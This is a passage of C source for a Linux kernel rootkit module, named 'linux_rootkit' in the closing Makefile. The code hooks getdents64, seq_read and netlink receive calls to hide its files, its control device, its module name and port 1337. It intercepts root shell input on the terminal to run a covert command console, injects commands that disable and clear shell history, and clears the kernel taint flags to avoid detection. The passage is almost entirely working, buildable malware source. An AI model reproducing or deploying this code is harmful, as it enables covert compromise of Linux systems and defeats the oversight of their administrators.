        } else if (!strcmp(tok[1], "port")) {
                if (n < 3)
                        return 5;
                flag = "port";
                arg = tok[2];
        } else if (!strcmp(tok[1], "comm")) {
                if (n < 3)
                        return 5;
                flag = "c";
                arg = tok[2];
        } else {
                arg = tok[1];
                if (arg[0] == ':') {
                        flag = "port";
                        arg++;
                } else if (arg[0] == '@') {
                        flag = "c";
                        arg++;
                } else if (arg[0] &&
                           strspn(arg, "0123456789") == strlen(arg)) {
                        return 5;
                } else {
                        flag = "f";
                }
        }

        strncpy(target, arg, sizeof target - 1);
        target[sizeof target - 1] = 0;
        if (!strcmp(flag, "f")) {
                int was_dot = target[0] == '.' &&
                        (target[1] == '/' ||
                         (target[1] == '.' && target[2] == '/'));

                while (target[0] == '.' && target[1] == '/')
                        memmove(target, target + 2, strlen(target + 2) + 1);
                if (target[0] != '/' && (was_dot || strchr(target, '/')) &&
                    cwd && cwd[0]) {
                        char j[600];

                        snprintf(j, sizeof j, "%s/%s", cwd, target);
                        strncpy(target, j, sizeof target - 1);
                        target[sizeof target - 1] = 0;
                }
                if (target[0] == '/')
                        norm_abs(target);
        }
        snprintf(out, cap, "%s -%s %s", unhide ? "unhide" : "hide",
                 flag, target);
        return 1;
}

static void build_list(char *o, size_t cap)
{
        unsigned long f;
        int i, len = 0;

        o[0] = 0;
        spin_lock_irqsave(&rtab, f);
        len += scnprintf(o + len, cap - len, " # aux>");
        if (n_nr) {
                len += scnprintf(o + len, cap - len, " f");
                for (i = 0; i < n_nr; i++) {
                        if (len >= (int)cap - 40) {
                                len += scnprintf(o + len, cap - len, " ...");
                                break;
                        }
                        len += scnprintf(o + len, cap - len, " %s%s",
                                         nr[i].name, nr[i].prot ? "*" : "");
                }
        }
        if (n_pr) {
                len += scnprintf(o + len, cap - len, " | port");
                for (i = 0; i < n_pr; i++) {
                        if (len >= (int)cap - 20) {
                                len += scnprintf(o + len, cap - len, " ...");
                                break;
                        }
                        len += scnprintf(o + len, cap - len, " %u%s",
                                         pr[i], pr_prot[i] ? "*" : "");
                }
        }
        if (n_cr) {
                len += scnprintf(o + len, cap - len, " | comm");
                for (i = 0; i < n_cr; i++) {
                        if (len >= (int)cap - 40) {
                                len += scnprintf(o + len, cap - len, " ...");
                                break;
                        }
                        len += scnprintf(o + len, cap - len, " %s", cr[i]);
                }
        }
        spin_unlock_irqrestore(&rtab, f);
        if (len > (int)cap - 2)
                len = (int)cap - 2;
        o[len++] = '\n';
        o[len] = 0;
}

static void tty_inject(struct tty_struct *tty, const char *s, int len)
{
        struct tty_port *port;
        unsigned long f;
        int n;

        if (!tty || len <= 0)
                return;
        port = tty->port;
        if (!port)
                return;
        spin_lock_irqsave(&port->lock, f);
        n = tty_insert_flip_string_fixed_flag(port,
                        (const unsigned char *)s, TTY_NORMAL, len);
        spin_unlock_irqrestore(&port->lock, f);
        if (n > 0)
                tty_flip_buffer_push(port);
}

static void console_apply(const char *line, struct path *pwd, int have,
                          int hist_ok)
{
        char tmp[CSZ], cmd[CSZ], msg[160], cwd[512];
        unsigned long f;
        int act;

        cwd[0] = 0;
        if (have && pwd) {
                char *q = d_path(pwd, cwd, sizeof cwd);

                if (!IS_ERR(q)) {
                        if (q != cwd)
                                memmove(cwd, q, strlen(q) + 1);
                } else {
                        cwd[0] = 0;
                }
        }
        strncpy(tmp, line, sizeof tmp - 1);
        tmp[sizeof tmp - 1] = 0;
        cq_out[0] = 0;
        act = console_parse(tmp, cwd, cmd, sizeof cmd);
        if (act == 1) {
                do_cmd(cmd);
                spin_lock_irqsave(&rtab, f);
                strncpy(msg, last_msg, sizeof msg - 1);
                msg[sizeof msg - 1] = 0;
                spin_unlock_irqrestore(&rtab, f);
                snprintf(cq_out, COUT_SZ, " # aux> %s\n", msg);
        } else if (act == 2) {
                build_list(cq_out, COUT_SZ);
        } else if (act == 3) {
                char c[] = "clear";

                do_cmd(c);
                snprintf(cq_out, COUT_SZ, " # aux> ok: cleared\n");
        } else if (act == 5) {
                snprintf(cq_out, COUT_SZ, " # aux> err: bad args\n");
        } else if (act == 6) {
                if (!hist_ok)
                        snprintf(cq_out, COUT_SZ,
                                 " # aux> err: history not supported in this shell\n");
                else
                        snprintf(cq_out, COUT_SZ,
                                 " # aux> ok: history off\n"
                                 "unset HISTFILE;HISTSIZE=0;history -c\n");
        } else if (act == 7) {
                if (!hist_ok)
                        snprintf(cq_out, COUT_SZ,
                                 " # aux> err: history not supported in this shell\n");
                else
                        snprintf(cq_out, COUT_SZ,
                                 " # aux> ok: history on\n"
                                 "HISTSIZE=1000;HISTFILESIZE=2000;HISTFILE=~/.bash_history\n");
        }
}

static void console_work_fn(struct work_struct *w)
{
        unsigned long f;
        char line[CSZ];
        struct tty_struct *tty;
        struct path pwd;
        int have, hist_ok;

        for (;;) {
                spin_lock_irqsave(&cq_lock, f);
                if (!cq_ready) {
                        spin_unlock_irqrestore(&cq_lock, f);
                        break;
                }
                memcpy(line, cq_line, sizeof line);
                tty = cq_tty;
                pwd = cq_pwd;
                have = cq_have_pwd;
                hist_ok = cq_hist_ok;
                cq_tty = NULL;
                cq_have_pwd = 0;
                cq_hist_ok = 0;
                cq_ready = 0;
                spin_unlock_irqrestore(&cq_lock, f);

                console_apply(line, &pwd, have, hist_ok);
                if (have)
                        path_put(&pwd);
                if (tty) {
                        tty_inject(tty, cq_out, (int)strlen(cq_out));
                        tty_kref_put(tty);
                }
        }
}

static int nr_ret(struct kretprobe_instance *ri, struct pt_regs *regs)
{
        struct nrctx *c = (struct nrctx *)ri->data;
        long ret = (long)regs->ax;
        struct cst *e = NULL;
        unsigned long f;
        char line[CSZ];
        int i, canon, matched = 0;
        unsigned int mlen = 0;

        if (ret <= 0 || !c->tty || !c->buf)
                return 0;
        if (ret > 64)
                ret = 64;
        if (!is_shell() || !uid_eq(current_euid(), GLOBAL_ROOT_UID))
                return 0;

        canon = (c->tty->termios.c_lflag & ICANON) != 0;

        spin_lock_irqsave(&cst_lock, f);
        for (i = 0; i < CTTY_MAX; i++)
                if (cst_tab[i].tty == c->tty) {
                        e = &cst_tab[i];
                        break;
                }
        if (!e) {
                for (i = 0; i < CTTY_MAX; i++)
                        if (!cst_tab[i].tty) {
                                e = &cst_tab[i];
                                break;
                        }
        }
        if (!e) {
                e = &cst_tab[0];
                for (i = 1; i < CTTY_MAX; i++)
                        if (time_before(cst_tab[i].last, e->last))
                                e = &cst_tab[i];
        }
        if (e->tty != c->tty) {
                e->tty = c->tty;
                e->len = 0;
                e->esc = 0;
        }
        e->last = jiffies;

        for (i = 0; i < ret; i++) {
                unsigned char ch = c->buf[i];

                if (e->esc == 1) {
                        if (ch == '[' || ch == 'O') {
                                e->esc = 2;
                                continue;
                        }
                        e->esc = 0;
                }
                if (e->esc == 2) {
                        if (ch >= 0x40 && ch <= 0x7e)
                                e->esc = 0;
                        continue;
                }
                if (ch == 0x1b) {
                        e->esc = 1;
                        continue;
                }
                if (ch == '\r' || ch == '\n') {
                        if (e->len && looks_cmd(e->buf, e->len)) {
                                memcpy(line, e->buf, e->len);
                                line[e->len] = 0;
                                mlen = e->len;
                                matched = 1;
                                if (canon) {
                                        int j;

                                        for (j = 0; j <= i; j++)
                                                if (c->buf[j] != '\n' &&
                                                    c->buf[j] != '\r')
                                                        c->buf[j] = ' ';
                                } else {
                                        c->buf[i] = 0x15;
                                }
                                e->len = 0;
                                break;
                        }
                        e->len = 0;
                } else if (ch == 0x7f || ch == 0x08) {
                        if (e->len)
                                e->len--;
                } else if (ch == 0x17) {
                        while (e->len && e->buf[e->len - 1] == ' ')
                                e->len--;
                        while (e->len && e->buf[e->len - 1] != ' ')
                                e->len--;
                } else if (ch == 0x15 || ch == 0x03) {
                        e->len = 0;
                } else if (ch >= 0x20 && ch < 0x7f) {
                        if (e->len < CSZ - 1)
                                e->buf[e->len++] = (char)ch;
                }
        }
        spin_unlock_irqrestore(&cst_lock, f);

        if (!matched)
                return 0;

        spin_lock_irqsave(&cq_lock, f);
        if (!cq_ready) {
                struct path pwd;
                int hp = 0;

                if (current->fs) {
                        get_fs_pwd(current->fs, &pwd);
                        hp = 1;
                }
                memcpy(cq_line, line, mlen + 1);
                if (hp)
                        cq_pwd = pwd;
                cq_have_pwd = hp;
                cq_hist_ok = hist_capable(current->comm);
                cq_tty = tty_kref_get(c->tty);
                cq_ready = 1;
                schedule_delayed_work(&console_work,
                                      msecs_to_jiffies(CMD_DELAY_MS));
        }
        spin_unlock_irqrestore(&cq_lock, f);
        return 0;
}

/* ================= registration ================= */
static struct kretprobe kr_nr = {
        .kp.symbol_name = "n_tty_read",
        .entry_handler = nr_entry, .handler = nr_ret,
        .data_size = sizeof(struct nrctx), .maxactive = 512,
};

static struct kretprobe kr_gd = {
        .kp.symbol_name = "__x64_sys_getdents64",
        .entry_handler = gd_entry, .handler = gd_ret,
        .data_size = sizeof(struct gdctx), .maxactive = 64,
};

static struct kretprobe kr_sr = {
        .kp.symbol_name = "seq_read",
        .entry_handler = sr_entry, .handler = sr_ret,
        .data_size = sizeof(struct srctx), .maxactive = 64,
};

static struct kretprobe kr_si = {
        .kp.symbol_name = "seq_read_iter",
        .entry_handler = si_entry, .handler = si_ret,
        .data_size = sizeof(struct sictx), .maxactive = 64,
};

static struct kretprobe kr_nl = {
        .kp.symbol_name = "netlink_recvmsg",
        .entry_handler = nl_entry, .handler = nl_ret,
        .data_size = sizeof(struct nlctx), .maxactive = 32,
};

typedef unsigned long (*kln_t)(const char *);
static kln_t kln;
static struct kprobe kp_kln = { .symbol_name = "kallsyms_lookup_name" };

static void clean_taint(void)
{
        unsigned long *tm;

        if (!kln)
                return;
        tm = (unsigned long *)kln("tainted_mask");
        if (tm)
                *tm &= ~(unsigned long)((1UL << 12) | (1UL << 13));
}

static void taint_work_fn(struct work_struct *w)
{
        clean_taint();
}
static DECLARE_DELAYED_WORK(taint_work, taint_work_fn);

static int __init aux_init(void)
{
        if (register_kprobe(&kp_kln) == 0) {
                kln = (kln_t)kp_kln.addr;
                unregister_kprobe(&kp_kln);
        }
        if (kln)
                ftbv = (ftbv_t)kln("find_task_by_vpid");

        add_name(HIDDEN_DIR, 1);
        add_name(CTL_NAME, 1);
        add_name(KBUILD_MODNAME, 1);
        add_port(1337, 1);

        if (misc_register(&ctl_dev))
                pr_err("aux: ctl device failed\n");
        if (register_kretprobe(&kr_gd))
                pr_err("aux: gd fail\n");
        if (register_kretprobe(&kr_sr))
                pr_err("aux: sr fail\n");
        if (register_kretprobe(&kr_si))
                pr_err("aux: si fail\n");
        if (register_kretprobe(&kr_nl))
                pr_err("aux: nl fail\n");
        if (register_kretprobe(&kr_nr))
                pr_err("aux: nr fail\n");
        schedule_delayed_work(&taint_work, msecs_to_jiffies(3000));
        return 0;
}

static void __exit aux_exit(void)
{
        struct tty_struct *tty;
        struct path pwd;
        unsigned long f;
        int hp;

        cancel_delayed_work_sync(&taint_work);
        unregister_kretprobe(&kr_nr);
        cancel_delayed_work_sync(&console_work);
        spin_lock_irqsave(&cq_lock, f);
        tty = cq_tty;
        pwd = cq_pwd;
        hp = cq_have_pwd;
        cq_tty = NULL;
        cq_have_pwd = 0;
        cq_hist_ok = 0;
        cq_ready = 0;
        spin_unlock_irqrestore(&cq_lock, f);
        if (hp)
                path_put(&pwd);
        if (tty)
                tty_kref_put(tty);
        unregister_kretprobe(&kr_nl);
        unregister_kretprobe(&kr_si);
        unregister_kretprobe(&kr_sr);
        unregister_kretprobe(&kr_gd);
        misc_deregister(&ctl_dev);
}

MODULE_LICENSE("GPL");
module_init(aux_init);
module_exit(aux_exit);
```
## Makefile
```Makefile
obj-m := linux_rootkit.o
ccflags-y := -Os
KDIR ?= /lib/modules/$(shell uname -r)/build

all:
        make -C $(KDIR) M=$(PWD) modules

clean:
        make -C $(KDIR) M=$(PWD) clean

```
